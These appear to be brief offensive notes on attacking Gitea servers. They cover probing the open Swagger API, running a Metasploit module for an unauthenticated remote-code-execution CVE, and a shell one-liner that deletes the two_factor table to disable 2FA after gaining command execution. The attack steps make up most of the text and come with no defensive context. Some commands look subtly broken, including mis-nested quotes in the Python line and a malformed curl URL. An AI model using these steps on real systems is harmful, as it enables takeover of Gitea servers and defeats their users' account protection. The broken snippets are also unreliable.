- Gitea is a self hosted git platform

# Swagger

- Gitea swagger api is open by default

```bash
$ curl \\giteaserver.com/api/swagger -X GET
```

- But it needs a token to use most of its functionality
    - Generated in `/user/settings/applications`




# CVE-2026-60004

- Unauthenticated rce via dispatch api 

```bash
msfconsole
msf> use exploit/multi/http/gitea_git_fetch_rce
msf> (set options)
msf> run
```

# Delete 2FA

- If command execution is available and 2fa is on , it can be disabled.

```bash
$ bash -c "python3 -c 'import sqlite3;conn=sqlite3.connect('gitea.db');conn.execute('delete from two_factor');conn.commit();conn.close()'"
```

